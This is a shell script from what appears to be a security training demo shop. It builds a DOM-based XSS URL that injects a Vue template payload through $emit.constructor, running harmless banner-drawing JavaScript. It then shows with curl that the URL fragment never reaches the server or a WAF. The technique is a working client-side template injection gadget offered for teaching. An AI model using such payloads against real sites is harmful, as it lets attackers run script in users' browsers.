#!/bin/sh
# Scenario 02 - A05 DOM-based XSS in the product search (client-side template
# injection in a Vue single-page app).
#
# The search term travels in the URL fragment (after "#"), which a browser
# never sends to the server, so this attack cannot be reproduced with curl and
# a WAF cannot see it. This script builds the attack URL for you to open in a
# browser, and then shows that the server receives nothing of the payload.
# Targets only this demo shop.
#
# Usage: scenarios/02_dom_xss.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"

# Build the attack URL entirely in Python, so the payload needs no shell
# quoting. The marker is harmless and visible: it sets the tab title and drops a
# red banner on the page. It uses single-quoted strings inside the double-quoted
# Function() argument -- no backticks -- so it stays valid JavaScript after the
# round-trip through the URL. No network calls; nothing is read or sent.
ATTACK_URL=$(BASE="$BASE" python3 -I - <<'PYEOF'
import os, urllib.parse

marker = (
    "document.title='XSS scenario-02';"
    "var b=document.createElement('div');"
    "b.id='xss-demo-banner';"
    "b.textContent='DOM XSS (scenario 02) executed in your browser';"
    "b.style.cssText='position:fixed;top:0;left:0;right:0;background:#c9301c;"
    "color:#fff;padding:10px;text-align:center;font-weight:700;z-index:99999';"
    "document.documentElement.setAttribute('data-xss-demo','scenario-02');"
    "document.body.appendChild(b)"
)
# $emit is a method on every component instance, so $emit.constructor is the
# Function constructor; it turns the marker string into running code.
payload = '{{$emit.constructor("' + marker + '")()}}'
print(os.environ["BASE"] + "/#/?q=" + urllib.parse.quote(payload, safe=""))
PYEOF
)

echo "1) Open this URL in a browser (through your SSH tunnel if the shop is on"
echo "   loopback). A red banner appears and the tab title becomes 'XSS scenario-02':"
echo
echo "   $ATTACK_URL"
echo
echo "2) The server never sees the payload, because it is in the URL fragment."
echo "   A browser opening the URL above requests only '/'. Showing that now:"
echo
code=$(curl -fsS -o /dev/null -w '%{http_code}' "$BASE/")
echo "   GET /            -> HTTP $code (the single-page app; no search term in the request)"
curl -fsS -o /dev/null "$BASE/api/products?q=would-be-seen-by-waf" || true
echo "   GET /api/products?q=...  <- only this form would ever reach a WAF"
echo
echo "Done. See docs/scenarios/02-dom-xss.en.md for how this would be fixed."
